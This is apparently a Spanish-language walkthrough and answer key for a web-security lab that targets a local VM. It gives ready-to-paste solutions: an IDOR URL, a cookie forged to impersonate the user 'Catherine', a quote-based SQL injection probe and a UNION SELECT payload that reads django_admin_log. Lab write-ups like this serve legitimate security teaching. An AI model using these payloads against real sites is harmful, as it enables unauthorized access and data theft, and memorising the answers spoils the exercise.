# H1 - Web

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Necesita el server web de la VM arriba (`http://10.168.192.7:8080/...`). No hay nada
> precalculable offline.
>
> 📍 **Todo esto se hace desde el navegador en Kali** — no hace falta SSH a la VM.

---

## 1. Guessable ID (IDOR)

El catálogo lista los IDs 1,2,3,4,6 pero salta el 5 — acceder directo:

```
http://10.168.192.7:8080/catalog/book/5
```

---

## 2. Debugging Code

Abrir F12 (DevTools) y revisar el HTML cerca del ISBN — suele haber info sensible comentada o en atributos ocultos.

---

## 3. Lier (manipulación de cookies)

Con una extensión tipo [Cookie Editor](https://chromewebstore.google.com/detail/cookie-editor/hlkenndednhfkekhgcdicdfddnkalmdm), setear la cookie `username` al valor `Catherine`.

---

## 4. SQL Injection Discovery

Probar romper la query con una comilla en el parámetro `status`:

```
http://10.168.192.7:8080/catalog/?status='
```

---

## 5. SQLi Fu (UNION-based)

```
http://10.168.192.7:8080/catalog/?status=' UNION SELECT object_repr FROM django_admin_log--
```
